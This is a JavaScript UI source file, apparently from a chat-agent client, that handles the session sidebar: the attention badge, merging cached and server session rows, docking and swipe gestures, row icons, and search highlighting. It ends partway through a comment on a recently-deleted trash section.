// A SILENT row is not asking either (#5 S4). Every monitor run is a new chat
// nobody opens, so an every-30-minutes monitor saying "unchanged" used to fill
// this band for ever. `silent` is the SERVER's fact — it states it only when the
// chat's whole output is a monitor run whose verdict asks nothing (baseline,
// unchanged, stopped) — and this predicate only consumes it; nothing here
// decides what a verdict means. It sits BELOW the waiting check: a monitor run
// holding a card still needs you, whatever it concluded.
function needsYou(info, state) {
  if (info.state === "waiting") return true;   // stopped; it cannot go on without you
  if (info.state === "running") return false;  // working; not asking for anything
  if (info.silent) return false;               // a monitor run with nothing to say
  return sessionUnread(info, state);
}

function partitionSessions(sessions, state) {
  const bands = { needsYou: [], active: [], pinned: [], rest: [] };
  const counts = { waiting: 0, running: 0, unread: 0 };
  for (const info of sessions) {
    const unread = sessionUnread(info, state);
    if (info.state === "waiting") counts.waiting++;
    if (info.state === "running") counts.running++;
    if (unread) counts.unread++;
    if (needsYou(info, state)) bands.needsYou.push(info);
    else if (info.state === "running") bands.active.push(info);
    else if (info.pinned) bands.pinned.push(info);
    else bands.rest.push(info);
  }
  return { bands, counts };
}
// SESSIONS_PARTITION_END

// ---- attention badge ----------------------------------------------------
// [ATTENTION-START]
// The durable count on the top-bar rail button: how many chats OTHER than the
// one on screen want you. It is the same question the rail's "Needs you" band
// answers, and that is exactly why it must not be answered twice.
//
// It used to be. The badge was written in two places — a `session_state` push
// ADDED a name, a `session_list` REPLACED the whole set — and a session_list is
// only ever requested when the rail is opened. So the badge's ground truth was
// refreshed by the act of opening the very list that would have shown you the
// answer, and between rail opens it drifted in both directions: reading a chat
// never decremented it (it counted chats you had already read), a background
// chat stopping for approval never incremented it (it missed the one thing that
// most literally needs you), and a reload started it EMPTY however many chats
// were waiting. Whichever way it was wrong, opening the rail refreshed it — so
// the number you acted on and the list you checked it against could never be
// caught disagreeing (#203).
//
// The shape that fixes it: the badge is a PURE FUNCTION of (rows, seen map,
// chat on screen), recomputed by its single owner whenever any of the three
// moves. Rows arrive from the server three ways — the session_list the rail
// requests, the recency rows every hello already carries (so a boot, a
// reconnect and a switch all re-derive it for free), and a pushed
// `session_state` for one chat. The seen map moves when you read a chat, which
// decrements the badge on the tap, with no round trip (L7).
//
// The MIRROR is deliberately not a source (L4): its rows carry a lagging `ts`
// and cannot see liveness at all (`state: ""`), so a cached list painting the
// rail must leave the badge alone rather than briefly claim a count it is not
// entitled to. The traffic runs the OTHER way instead — see `railRows`.
const attentionSessions = new Set();
let attentionRows = []; // last AUTHORITATIVE rows; the mirror's never land here

// Rows from the server, wholesale (a session_list, or a hello's recency list).
// Kept WHOLE, not reduced to the three fields the count reads: these are the
// best rows this device holds, and `railRows` renders them when the mirror
// cannot.
function setAttentionRows(rows) {
  attentionRows = (rows || []).filter((info) => info && info.name).map((info) => ({ ...info }));
  refreshBadge();
}

// One chat's state, pushed while you are elsewhere. Stamped with the SERVER's
// clock — the instant the transition was published, carried on the event
// (#232). It used to be stamped here, on the grounds that `sessionUnread`
// compares it against the seen map and that map was this device's clock too.
// That reasoning ended when the ledger became the owner's: the last-output
// stamp and the last-look stamp have to be in one clock, and only one of them
// can be. A server too old to send it falls back to this device's, corrected
// by whatever skew the hello reported — which is the old behaviour when there
// is none. The push carries a title, so a chat this device has never listed is
// still renderable when the count names it. One pushed row, applied WHOLE — a
// row, never a patch, so a duplicate costs nothing and a missed one is repaired
// by the next row for that chat.
function noteAttention(pushed, at) {
  const name = pushed && pushed.name;
  if (!name) return;
  const now = Number(at) || serverNow() / 1000;
  // A push announcing a chat has STOPPED — finished, or holding — is announcing
  // that something landed in it, so it moves the OUTPUT stamp too. Without
  // that, unread would go on comparing against whatever the last list said and
  // a background turn's answer would show no dot until the next one arrived
  // (#203). A `running` push says only that work started: `ts` moves, `out`
  // does not — the same distinction the stamps exist to draw.
  //
  // WHEN it last spoke is the SERVER's fact when the row states it (#275).
  // This used to be inferred from the row's arrival, which is not the same
  // question and is only accidentally the same answer: it is right for the
  // case above and wrong for every other reason a row gets published — a
  // rename on another device, a chat being loaded — each of which announced
  // output that never happened and raised a dot for it. Kept as the fallback,
  // because a server too old to send `out` still needs the #203 case to work,
  // and because a row that has never spoken sends nothing to prefer.
  const spoke = Number(pushed.out) || 0;
  const stamps = pushed.state === "running"
    ? { ts: now }
    : { ts: now, out: spoke || now };
  // Empty is "no opinion", not "it is empty now": a row whose derivation had
  // nothing to say must not blank a preview or a title this device can still
  // show. Every field the server DOES have an opinion about wins.
  const known = { state: pushed.state || "" };
  for (const field of ["title", "snippet", "origin", "cwd"]) {
    if (pushed[field]) known[field] = pushed[field];
  }
  // Unlike the text fields, absence IS an opinion here: the server states
  // `silent` on every row it holds true, so a row without it is a chat that
  // has said something since (#5 S4). A stale `true` would hide that.
  known.silent = Boolean(pushed.silent);
  const row = attentionRows.find((info) => info.name === name);
  if (row) Object.assign(row, known, stamps);
  else attentionRows.push({ name, ...known, ...stamps });
  refreshBadge();
}

// THE COUNT'S OWN ROWS ARE ALWAYS RENDERABLE. This is the other half of the
// fix above, and without it the first half reads as a worse bug than the one it
// replaced (#203 follow-up).
//
// The rail paints from the offline mirror FIRST — that is what makes a swipe
// instant and what makes it work with no socket at all. But a mirror row cannot
// carry liveness (`state: ""`, by its own admission) and its `ts` is as old as
// the last sync. So a rail painted from the mirror alone has NO `Active now`
// band — it structurally cannot know a chat is running — and can miss the very
// chat the count is counting, whose stamp moved after the last sync. Once the
// count became authoritative and the list did not, the two visibly disagreed:
// the badge said 1 and the list you opened to answer it was empty.
//
// It is not a race you can win by waiting. On a phone the socket is usually
// still reconnecting when the rail opens, and `requestSessions` deliberately
// does not even ASK while it is down — so the mismatch lasts as long as the
// reconnect does.
//
// So the authoritative rows are laid OVER the cached ones for the two facts
// that decide a band, and any the mirror has never synced are appended rather
// than dropped: the count can never name a chat that is nowhere on screen. The
// mirror keeps everything the server row has no opinion about (snippet, cwd,
// pin). Search is exempt from the APPEND half only — ranked results are an
// answer to a question, and a row that does not match it is not an omission.
function railRows(cached, searching) {
  const live = new Map(attentionRows.map((info) => [info.name, info]));
  const merged = (cached || []).map((row) => {
    const known = live.get(row.name);
    if (!known) return row;
    live.delete(row.name);
    return {
      ...row,
      state: known.state || "",
      ts: Math.max(Number(known.ts) || 0, Number(row.ts) || 0),
      out: Math.max(Number(known.out) || 0, Number(row.out) || 0),
      // The server's preview is fresher than the mirror's whenever it has one:
      // it derives from the conversation this process is holding, so it moves
      // with the turn rather than with the last sync.
      title: known.title || row.title || "",
      snippet: known.snippet || row.snippet || "",
      // A band-deciding fact like `state`: the authoritative row's word wins.
      silent: Boolean(known.silent),
    };
  });
  if (searching) return merged;
  for (const known of live.values()) merged.push({ ...known, snippet: "", cwd: "" });
  // The bands below `Needs you` are date buckets, which only read as buckets
  // while the rows descend — an appended row would otherwise land under
  // whatever heading happened to be open when it was pushed on.
  merged.sort((a, b) => (Number(b.ts) || 0) - (Number(a.ts) || 0));
  return merged;
}

// A chat that no longer exists must leave the count with it — the roster is
// the only thing that would otherwise go on naming it.
function forgetAttention(name) {
  if (!name) return;
  attentionRows = attentionRows.filter((info) => info.name !== name);
  refreshBadge();
}

function refreshBadge() {
  const state = { seen: seenAt, since: seenSince, floor: seenFloor, current: currentSession };
  attentionSessions.clear();
  for (const info of attentionRows) {
    // The chat on screen is never counted, whatever its state: an approval it
    // is holding is a card in front of you, not somewhere else to go. This is
    // the same rule `sessionUnread` already applies, extended to liveness.
    if (info.name !== currentSession && needsYou(info, state)) {
      attentionSessions.add(info.name);
    }
  }
  const badge = $("back-badge");
  if (attentionSessions.size) {
    badge.textContent = String(attentionSessions.size);
    badge.hidden = false;
  } else {
    badge.hidden = true;
  }
}
// [ATTENTION-END]

let lastSessionEvent = null; // last session_list, so re-renders work offline

// The list is rendered from the local mirror FIRST and replaced by the server's
// answer when it arrives. Online that just means the rail paints instantly
// instead of after a round trip; offline it is the only source, and search
// keeps working because the ranking is a port of the server's own tiers
// (offlineRank) rather than a different, weaker matcher.
//
// What it paints is the mirror UNDER the best rows this device holds
// (`railRows`) — a mirror row cannot see liveness, so on its own it renders a
// rail with no `Active now` band and no sign of whatever the count is counting.
async function renderOfflineSessions(query) {
  const metas = await offlineList();
  const found = offlineRanked(metas || [], query || "");
  const cached = found.sessions.map((meta) => ({
    name: meta.name,
    title: meta.title,
    // The line the match is ON, when there is one — same rule as the server's
    // rows (`SessionLog._match_row`), so a row does not change its story when
    // the authoritative list lands over the cached one.
    snippet: offlineMatchLine(meta, found.words) || meta.snippet,
    ts: meta.ts,
    out: meta.out || 0, // last output as of the last sync (#203)
    silent: Boolean(meta.silent), // as of the last sync, like `out` (#5 S4)
    state: "", // liveness is a server fact; a mirror can only lie about it
    cwd: "",
    origin: meta.origin,
    pinned: pinnedFor(meta.name, meta.pinned),
  }));
  // Not `metas.length`: a device that has connected but never finished a sync
  // still has rows worth painting, and they are the ones the count names.
  const sessions = railRows(cached, Boolean((query || "").trim()));
  if (!sessions.length) return false;
  renderSessions({
    type: "session_list",
    current: currentSession,
    fromCache: true,
    approx: found.approximate,
    sessions,
  });
  return true;
}

// Paint the rail, and ask the server ONLY when asking would tell us something.
//
// This used to ask every time — on every rail open, drag, dock and hello — and
// that was the refresh mechanism: the list was only ever as current as the
// last time you opened it. With the roster published ([ROSTER]) the client is
// already current, so opening the rail is a local act and should cost no round
// trip (L7). Two things still genuinely need the server:
//
//   a SEARCH — a ranked answer over every message, which no local state holds;
//   an INCOMPLETE roster — a fresh connection knows only the recency head the
//     hello carried, and a reconnect knows it missed deltas it can never be
//     sent again. Both are `rosterComplete === false`, and both are repaired
//     by exactly one list.
//
// Take that guard away and the poll comes back; leave the roster's staleness
// implicit and this becomes a client that quietly shows old rows forever.
function requestSessions(query) {
  // The server's rows are decorated with pin state from the in-memory mirror,
  // so make sure it is current before the response lands — otherwise the
  // pinned band silently empties in the window after a reload.
  offlineRefreshMetaMap();
  renderOfflineSessions(query);
  const searching = Boolean((query || "").trim());
  if (rosterComplete && !searching) return;
  // Don't call send() while offline: its toast would fire on every keystroke
  // for a condition the offline bar already states.
  if (ws && ws.readyState === WebSocket.OPEN) send({ type: "sessions", query });
}

$("sessions-search").addEventListener("input", () => { railCursor = null; });
// The highlight means "Enter opens this", which is only true while the field
// has the keyboard — a docked list otherwise keeps a stale cursor on screen.
$("sessions-search").addEventListener("blur", () => {
  railCursor = null;
  for (const row of railCursorRows()) row.classList.remove("active");
});
$("sessions-search").addEventListener(
  "input",
  debounce(() => requestSessions($("sessions-search").value), 150)
);

// ---- the session rail ----------------------------------------------------
// [RAIL-START]
// The sessions list is a LEFT SLIDE-OVER, not a full screen — and that is
// structural, not cosmetic. At a wide viewport the very same panel docks open
// as a permanent sidebar, so phone and desktop run ONE navigation model at two
// widths; a full-screen list would be a separate SCREEN, i.e. a second model
// that would have to be reconciled with the first later. The sliver of chat
// left visible behind it does three jobs a full screen cannot: it says "this is
// temporary, you are still in that chat", it gives a tap-to-dismiss target that
// isn't a back button, and it makes obvious that the transcript underneath is
// untouched.
//
// There is deliberately no drag-to-CLOSE on the list: a leftward drag on a row
// is already swipe-to-delete, and two recognizers on one surface is exactly the
// collision that cost #169 its per-row delete. Closing is the scrim, the button,
// or Escape.
const RAIL_DOCK_MIN = 900; // px of viewport width at which the rail docks open

// Docked is TWO facts, not one. `railDocked()` is the viewport's: there is room
// for a sidebar. `railFiledAway()` is the OWNER's: they have put it away on this
// screen, and want the whole window for the chat.
//
// Only the width used to count, and the consequence was a dead control — the
// topbar's chats button and the toggle chord both routed to `closeSessionRail`, which refuses
// while docked, so on the only screens wide enough to dock there was no way to
// hide the list at all. The two facts are deliberately separate writers: this
// preference is written ONLY by the toggle and by an explicit open, never by
// `closeSessionRail` — that function is the slide-over's dismiss (the scrim,
// Escape, picking a chat) and if it filed the sidebar away, every tap on a chat
// row would close the sidebar on desktop.
//
// It lives in localStorage rather than on the server because it is a fact about
// this SCREEN — the laptop's sidebar has nothing to say about the phone's.
const RAIL_HIDDEN_KEY = "aish-rail-hidden";

function railDocked() { return innerWidth >= RAIL_DOCK_MIN; }
function railIsOpen() { return document.body.classList.contains("rail-open"); }
function railFiledAway() {
  try { return localStorage.getItem(RAIL_HIDDEN_KEY) === "1"; } catch (e) { return false; }
}
function setRailFiledAway(away) {
  try {
    if (away) localStorage.setItem(RAIL_HIDDEN_KEY, "1");
    else localStorage.removeItem(RAIL_HIDDEN_KEY);
  } catch (e) { /* private mode: the sidebar simply comes back next load */ }
}
function railWidth() {
  return $("session-rail").offsetWidth || Math.min(innerWidth * 0.86, 380);
}

function openSessionRail(query = "") {
  // An explicit open is the owner asking for the list, so it unfiles a sidebar
  // they had put away — /resume and ⌘B must be able to bring it back.
  if (railDocked()) setRailFiledAway(false);
  // Whatever else owns the screen stands down first — the rail is not a sheet
  // and does not stack with one. DOCKED it is not a mode and does not overlap
  // anything (the sheets are inset beside it), so there it stands nothing down:
  // showing the sidebar must not close the dossier you opened it to compare.
  if (!railDocked()) {
    for (const sheet of document.querySelectorAll(".sheet")) sheet.hidden = true;
    for (const menu of document.querySelectorAll(".popover-menu")) menu.hidden = true;
    $("backdrop").hidden = true;
  }
  document.body.classList.remove("rail-dragging");
  document.body.classList.add("rail-open");
  clearRailDragStyles();
  syncRailToggle();
  $("sessions-search").value = query;
  // Auto-focus only where a hardware keyboard is likely: on touch devices
  // focusing would throw the on-screen keyboard over the list before the user
  // has even seen it — there, browsing is the common case and a tap on the
  // field opts into searching.
  if (FINE_POINTER) {
    // Focus only after layout settles: focusing synchronously lets iOS measure
    // the input at its pre-layout position and pan the whole layout absurdly
    // far to "reveal" it (#24). preventScroll stops the browser's own reveal.
    requestAnimationFrame(() =>
      requestAnimationFrame(() => {
        $("sessions-search").focus({ preventScroll: true });
        setTimeout(() => reportViewport("search-focused"), 600);
      })
    );
  }
  requestSessions(query);
}

// Dismissing the SLIDE-OVER: the scrim, Escape, picking a chat, starting a new
// one. Docked, none of those mean "put the sidebar away" — they are the ordinary
// business of a list that is simply always there — so it still refuses, and the
// owner's preference is untouched.
function closeSessionRail() {
  if (railDocked()) return; // docked open is its resting state, not a mode
  hideRail();
}

// Putting the SIDEBAR away: the one deliberate act, and the only writer of the
// preference in this direction.
function fileRailAway() {
  setRailFiledAway(true);
  hideRail();
}

function hideRail() {
  const active = document.activeElement;
  if (active && active.closest("#session-rail")) active.blur();
  document.body.classList.remove("rail-open", "rail-dragging");
  clearRailDragStyles();
  syncRailToggle();
  snapViewportSoon();
}

function toggleSessionRail() {
  if (!railIsOpen()) openSessionRail("");
  else if (railDocked()) fileRailAway();
  else closeSessionRail();
}

// The half of the toggle's state that CSS cannot express: what the control is
// CALLED right now, and whether a screen reader is told it is pressed. The
// glyph, the fill and the tint all derive from `body.rail-open` in the
// stylesheet, so this adds no second opinion about which state is painted — it
// only names it. Docked, the name is what the tap will DO (Hide/Show), because
// there the button is a switch whose position you can see; as a slide-over it
// stays "Chats", because there it opens a list and nothing is toggling.
function syncRailToggle() {
  const chip = $("back-chip");
  if (!chip) return;
  const docked = railDocked();
  const showing = railIsOpen();
  const label = !docked ? "Chats" : showing ? "Hide chats" : "Show chats";
  // The tooltip names the chord that does what the tap does (#384) — on a
  // pointer that has a keyboard, the console button's convention. The tap is
  // toggleSessionRail in every state and so is the rail chord (⌘B), so one
  // hint is honest everywhere; the search chord (⌘K) is NOT named here, since
  // on an open list it only focuses the field and would name a chord that
  // does not hide. Guarded by typeof: this block is loaded on its own by
  // tests/js/test_session_rail.js, where neither identifier exists; in the app
  // both are initialised before the first call.
  const hints = typeof CHORD_HINTS === "object" && typeof FINE_POINTER !== "undefined" && FINE_POINTER
    ? CHORD_HINTS : null;
  const hint = !hints ? "" : ` (${hints.rail})`;
  chip.title = label + hint;
  chip.setAttribute("aria-label", label);
  // aria-pressed only where the control IS a switch. On a phone it opens an
  // overlay that the scrim and a swipe also close, so announcing a pressed
  // state would describe a toggle the user does not have.
  if (docked) chip.setAttribute("aria-pressed", showing ? "true" : "false");
  else chip.removeAttribute("aria-pressed");
}

function clearRailDragStyles() {
  $("session-rail").style.transform = "";
  $("rail-scrim").style.opacity = "";
}

// The finger-following half of the edge gesture (see [RAILSWIPE]). The panel is
// laid out off-screen by CSS and dragged in with an inline transform; the class
// takes over again the moment the finger lifts, so no drag can leave the rail
// resting somewhere the stylesheet doesn't know about.
function beginRailDrag() {
  if (railDocked()) return;
  document.body.classList.add("rail-dragging");
  requestSessions($("sessions-search").value || "");
}

function dragRailTo(progress) {
  if (!document.body.classList.contains("rail-dragging")) return;
  $("session-rail").style.transform = `translateX(${-(1 - progress) * railWidth()}px)`;
  $("rail-scrim").style.opacity = String(progress);
}

function endRailDrag(open) {
  document.body.classList.remove("rail-dragging");
  clearRailDragStyles();
  if (open) openSessionRail("");
  else closeSessionRail();
}

// The scrim IS a dismiss target — the sliver of chat you can still see is what
// says the rail is temporary, and tapping it is what makes that true.
$("rail-scrim").onclick = () => closeSessionRail();

// …and so is a leftward drag on the panel itself: the exact inverse of the
// gesture that opened it, which is the first thing a hand reaches for to push
// something back off the screen. It is available because rows no longer own a
// horizontal gesture — the swipe-to-delete they used to carry meant this very
// drag deleted a chat instead, which is both surprising and the destructive
// reading of an ambiguous gesture.
(function attachRailCloseSwipe() {
  const rail = $("session-rail");
  let sx = 0, sy = 0, tracking = false, claimed = false;
  rail.addEventListener("touchstart", (event) => {
    tracking = false;
    if (event.touches.length !== 1 || railDocked() || !railIsOpen()) return;
    sx = event.touches[0].clientX;
    sy = event.touches[0].clientY;
    tracking = true;
    claimed = false;
  }, { passive: true });

  rail.addEventListener("touchmove", (event) => {
    if (!tracking) return;
    const dx = event.touches[0].clientX - sx;
    const dy = event.touches[0].clientY - sy;
    if (!claimed) {
      if (Math.abs(dx) < RAIL_AXIS_AT && Math.abs(dy) < RAIL_AXIS_AT) return;
      // The list scrolls vertically; a scroll must never drag the panel.
      if (dx >= 0 || Math.abs(dx) < Math.abs(dy) * 1.4) { tracking = false; return; }
      claimed = true;
      document.body.classList.add("rail-dragging");
    }
    // Dragging TOWARD closed: progress runs 1 → 0.
    dragRailTo(Math.max(0, Math.min(1, 1 + dx / railWidth())));
  }, { passive: true });

  const finish = (event) => {
    if (!tracking) return;
    tracking = false;
    if (!claimed) return;
    claimed = false;
    const touch = event.changedTouches[0];
    const dx = touch ? touch.clientX - sx : 0;
    // Past a third of the way back, let go of it; otherwise settle open again.
    endRailDrag(dx > -railWidth() * RAIL_COMMIT_AT);
  };
  rail.addEventListener("touchend", finish);
  rail.addEventListener("touchcancel", finish);
})();

// Docking is a viewport fact, so it is re-read on resize. Both directions
// matter: growing past the breakpoint must not leave a docked layout inset for
// a panel that isn't shown, and shrinking below it must not strand a rail that
// was never deliberately opened sitting over the chat.
addEventListener("resize", () => {
  if (railDocked()) {
    // Growing past the breakpoint restores what the owner last chose here, not
    // an unconditional open: a sidebar they filed away must stay away across a
    // window resize, or every drag of the window edge undoes the decision.
    const show = !railFiledAway();
    if (show !== railIsOpen()) {
      document.body.classList.toggle("rail-open", show);
      if (show) requestSessions($("sessions-search").value || "");
    }
    // Crossing the breakpoint changes what the control IS, not just its state,
    // so the wording is re-derived even when nothing opened or closed.
    syncRailToggle();
    return;
  }
  document.body.classList.remove("rail-open", "rail-dragging");
  clearRailDragStyles();
  syncRailToggle();
});

// At a docked width the rail starts open unless it was filed away. Only the
// CLASS is set here — filling it is left to the first hello, because this runs
// at module load, before the offline layer the list paints from is ready.
if (railDocked() && !railFiledAway()) document.body.classList.add("rail-open");
syncRailToggle();
// [RAIL-END]

// Only the states the user can act on. "idle but open in server memory" is
// an implementation detail — resume behaves identically either way.
const STATE_BADGES = {
  running: ["Running", "st-running"],
  waiting: ["Needs approval", "st-waiting"],
};

const DAY_MS = 86400000;
function dayStart(stamp) {
  const day = new Date(stamp);
  day.setHours(0, 0, 0, 0);
  return +day;
}

function sessionGroup(ts) {
  const now = Date.now();
  const ms = ts * 1000;
  if (now - ms < 8 * 3600 * 1000) return "Recent";
  const today = dayStart(now);
  const day = dayStart(ms);
  if (day >= today) return "Today";
  if (day >= today - DAY_MS) return "Yesterday";
  if (day >= today - 7 * DAY_MS) return "Previous 7 days";
  return "Older";
}

// Within the last hour, show relative time ("just now", "2m") — for something
// touched minutes ago an absolute clock reading forces mental arithmetic.
// Older entries fall back to a 24h absolute time (never AM/PM), gaining a
// weekday past midnight and a date past a week.
function sessionStamp(ts) {
  const ms = ts * 1000;
  const now = Date.now();
  const delta = now - ms;
  if (delta < 60 * 1000) return "just now";
  if (delta < 3600 * 1000) return `${Math.floor(delta / 60000)}m`;
  const date = new Date(ms);
  const time = date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", hour12: false });
  const today = dayStart(now);
  const day = dayStart(date);
  if (day >= today) return time;
  if (day >= today - 6 * DAY_MS)
    return `${date.toLocaleDateString([], { weekday: "short" })} ${time}`;
  return `${date.toLocaleDateString([], { day: "numeric", month: "short" })}, ${time}`;
}

// The row icon answers ONE question: what is the state of this chat? It used to
// answer two badly — a blue tick for "this is the chat you're in" (which the
// row's own highlight already says, and which read as "done"), and a provenance
// glyph only when nothing else was showing, so a screen of ordinary chats was a
// screen of identical grey icons. Now: attention states win, then provenance,
// then a plain chat mark — and "current" is not an icon at all.
const SESSION_ICONS = {
  waiting: `<svg viewBox="0 0 24 24"><path d="M12 3.5 21 19H3z" fill="none" stroke="var(--orange)" stroke-width="1.8" stroke-linejoin="round"/><path d="M12 10v3.6M12 16.4v.1" stroke="var(--orange)" stroke-width="1.9" stroke-linecap="round"/></svg>`,
  chat: `<svg viewBox="0 0 24 24"><path d="M4 6.5a2 2 0 0 1 2-2h12a2 2 0 0 1 2 2v8a2 2 0 0 1-2 2H9l-4 3.2V16.5a2 2 0 0 1-1-1.7z" fill="none" stroke="var(--dim)" stroke-width="1.7" stroke-linejoin="round"/></svg>`,
  schedule: `<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="8" fill="none" stroke="var(--purple, #a78bfa)" stroke-width="1.8"/><path d="M12 7.4V12l3 1.8" fill="none" stroke="var(--purple, #a78bfa)" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg>`,
  email: `<svg viewBox="0 0 24 24"><rect x="3.5" y="5.5" width="17" height="13" rx="2.5" fill="none" stroke="var(--purple, #a78bfa)" stroke-width="1.8"/><path d="M4.5 8l7.5 5 7.5-5" fill="none" stroke="var(--purple, #a78bfa)" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg>`,
  webhook: `<svg viewBox="0 0 24 24"><path d="M13 4.5 6.5 13H12l-1 6.5L17.5 11H12z" fill="none" stroke="var(--purple, #a78bfa)" stroke-width="1.8" stroke-linejoin="round"/></svg>`,
};

const ORIGIN_LABELS = { email: "started by email", schedule: "scheduled", webhook: "started by a webhook" };

function sessionIcon(info) {
  const wrap = document.createElement("span");
  wrap.className = "row-icon";
  const auto = info.origin && info.origin !== "user" ? info.origin : "";
  if (info.state === "running") {
    wrap.className += " ic-running";
    wrap.innerHTML = '<span class="spin"></span>';
    wrap.title = "working";
  } else if (info.state === "waiting") {
    wrap.className += " ic-waiting";
    wrap.innerHTML = SESSION_ICONS.waiting;
    wrap.title = "needs your approval";
  } else if (auto) {
    // An unrecognised origin still reads as automation rather than as a chat.
    wrap.className += " ic-auto";
    wrap.innerHTML = SESSION_ICONS[auto] || SESSION_ICONS.webhook;
    wrap.title = ORIGIN_LABELS[auto] || `started by ${auto}`;
  } else {
    wrap.className += " ic-chat";
    wrap.innerHTML = SESSION_ICONS.chat;
  }
  return wrap;
}

// [SEARCH-HIGHLIGHT-START]
// Paint the searched words inside a row's own text. A quote you have to re-read
// to find the word you typed is barely better than no quote (#266) — and on a
// phone the row is one truncated line, so the match has to be findable at a
// glance or it is not there at all. Text nodes and one element per hit: the
// text is a chat's contents and never becomes markup.
function paintMatch(el, text, words) {
  el.textContent = "";
  const lower = (text || "").toLowerCase();
  let at = 0;
  while (at < text.length) {
    let hit = -1;
    let len = 0;
    for (const word of words) {
      const found = word ? lower.indexOf(word, at) : -1;
      if (found >= 0 && (hit < 0 || found < hit || (found === hit && word.length > len))) {
        hit = found;
        len = word.length;
      }
    }
    if (hit < 0) break;
    if (hit > at) el.appendChild(document.createTextNode(text.slice(at, hit)));
    const mark = document.createElement("mark");
    mark.textContent = text.slice(hit, hit + len);
    el.appendChild(mark);
    at = hit + len;
  }
  if (at < text.length) el.appendChild(document.createTextNode(text.slice(at)));
}
// [SEARCH-HIGHLIGHT-END]

function sessionRow(info, current, opts = {}) {
  const isCurrent = info.name === current;
  const row = document.createElement("button");
  row.className = "row session-row" + (isCurrent ? " current" : "");
  if (opts.unread) row.classList.add("unread");
  const body = document.createElement("span");
  body.className = "session-body";
  const head = document.createElement("span");
  head.className = "line";
  const title = document.createElement("span");
  title.className = "title";
  if (opts.match && opts.match.length) paintMatch(title, info.title, opts.match);
  else title.textContent = info.title;
  head.appendChild(title);
  const badgeSpec = STATE_BADGES[info.state];
  if (badgeSpec) {
    const badge = document.createElement("span");
    badge.className = `badge ${badgeSpec[1]}`;
    badge.textContent = badgeSpec[0];
    head.appendChild(badge);
  }
  body.appendChild(head);
  if (info.cwd) {
    const dir = document.createElement("span");
    dir.className = "session-dir mono";
    dir.innerHTML = '<svg viewBox="0 0 24 24"><path d="M3.5 6.8a2 2 0 0 1 2-2h3.4l2 2.2h7.6a2 2 0 0 1 2 2v8.2a2 2 0 0 1-2 2h-13a2 2 0 0 1-2-2z" fill="none" stroke="currentColor" stroke-width="1.8"/></svg>';
    dir.appendChild(document.createTextNode(abbreviatePath(info.cwd)));
    body.appendChild(dir);
  }
  if (info.snippet) {
    const snippet = document.createElement("span");
    snippet.className = "snippet";
    if (opts.match && opts.match.length) paintMatch(snippet, info.snippet, opts.match);
    else snippet.textContent = info.snippet;
    body.appendChild(snippet);
  }
  const right = document.createElement("span");
  right.className = "session-right";
  const stampLine = document.createElement("span");
  stampLine.className = "stamp-line";
  const stamp = document.createElement("span");
  stamp.className = "stamp";
  stamp.textContent = sessionStamp(info.ts);
  stampLine.append(stamp);
  // Pinned is ONE concept (#165's offline pin absorbed it): a pinned chat sits
  // in its own band at the top AND is never evicted from the offline mirror.
  // It goes BELOW the stamp, in the space the row's trash control used to take,
  // rather than beside it — stacked in the corner, the two of them were eating
  // the title's width for a mark that is decoration next to the title itself.
  right.append(stampLine);
  if (info.pinned) {
    const pin = document.createElement("span");
    pin.className = "row-pin";
    pin.title = "pinned — kept at the top and available offline";
    pin.innerHTML = PIN_SVG;
    right.append(pin);
  }
  // Unread is a BADGE on the status icon, not a column of its own. A leading
  // slot is the mail convention, but mail rows are wide and these are not: an
  // always-reserved 12px gutter on a phone-width panel spent real title space
  // on a state most rows do not have. Cornering it on the icon costs nothing,
  // is the notification-dot convention, and still reads at a glance.
  const icon = sessionIcon(info);
  if (opts.unread) {
    const dot = document.createElement("span");
    dot.className = "unread-dot";
    dot.setAttribute("aria-label", "unread");
    icon.appendChild(dot);
  }
  row.append(icon, body, right);
  return railRow(row, info);
}

// A pushpin standing UPRIGHT and solid — pinned. The tilted, hollow version of
// the same shape means "not pinned" and only appears in the chat menu, where
// both states exist; a row only ever shows the pinned one. Upright-vs-tilted is
// the distinction to keep: a pin lying at an angle reads as one not pushed in,
// which is why the first version (tilted AND blue) read backwards.
const PIN_SVG =
  '<svg viewBox="0 0 24 24"><path d="M16 12V4h1V2H7v2h1v8l-2 2v2h5.2v6h1.6v-6H18v-2z" fill="currentColor"/></svg>';

// A rail row is just a row now. It used to ride over a red Delete button on a
// left-swipe, and that gesture had to go: leftward on this panel is the natural
// way to push it back off screen, and having the same drag mean "delete this
// chat" instead was both surprising and the more destructive reading of an
// ambiguous gesture. Deleting lives in the chat menu, which is where a rare,
// irreversible action belongs — and where it already was.
function railRow(row, info) {
  row.dataset.name = info.name; // so the "you are here" mark can move in place
  row.onclick = () => {
    resumeSession(info.name); // the socket if there is one, else the mirror
    closeSessionRail();
  };
  return row;
}

// Which chat you are in is a LOCAL fact — the client moves on the tap and the
// server's `current` only catches up a round trip later. On a docked rail that
// showed as the row you just tapped staying plain while the row you LEFT went
// on claiming to be current, which is the same "your tap wasn't heard" the
// transcript used to say. Repainted in place rather than by re-rendering the
// list: the list's CONTENT is still the server's to supply.
function refreshRailCurrent() {
  for (const row of document.querySelectorAll("#sessions-list .session-row")) {
    row.classList.toggle("current", row.dataset.name === currentSession);
  }
}

// [TRASH-START]
// RECENTLY DELETED — the way back from a delete (#177).
//
// Deleting a chat was one unlink and there was no way back from it. The server
// now moves the log to a trash it purges after 30 days; this is the surface
// that makes that reachable, without which the trash is only a slower delete.
//
// Four things about this section are deliberate and each one is a trap avoided:
//
// 1. IT IS NOT A BAND. `Needs you` / `Active now` / `Pinned` / the date buckets
//    are one list of chats you can open, ordered by attention; these are chats
//    that DO NOT EXIST any more. So it sits under all of them, collapsed,
//    behind its own count — the iOS Photos/Notes placement — and its rows are
//    not `sessionRow`s. A deleted chat rendered as an ordinary row would be
//    tappable straight into `resumeSession`, which is the "no such chat" error
//    [FORGET-SESSION] exists to stop.
// 2. THE LIST IS THE SERVER'S. There is no local copy and no optimistic edit
//    (the one place in the rail where L7 does not apply): the trash is one
//    directory on one machine, every device must agree about what is in it,
//    and a restore on the laptop has to take the row off the phone. So the
//    server publishes `trash_list` to EVERY client on every change, this asks
//    for it once per connection, and nothing here paints a row the server has
//    not stated.
// 3. RESTORE AND PERMANENT DELETE ARE ACTS ([ACK-LEDGER]). Neither claims
//    anything on screen before the server answers — the list only moves when
//    the next `trash_list` lands — so neither needs a `lost` repair, and the
//    UI can never be left saying a chat came back when it did not.
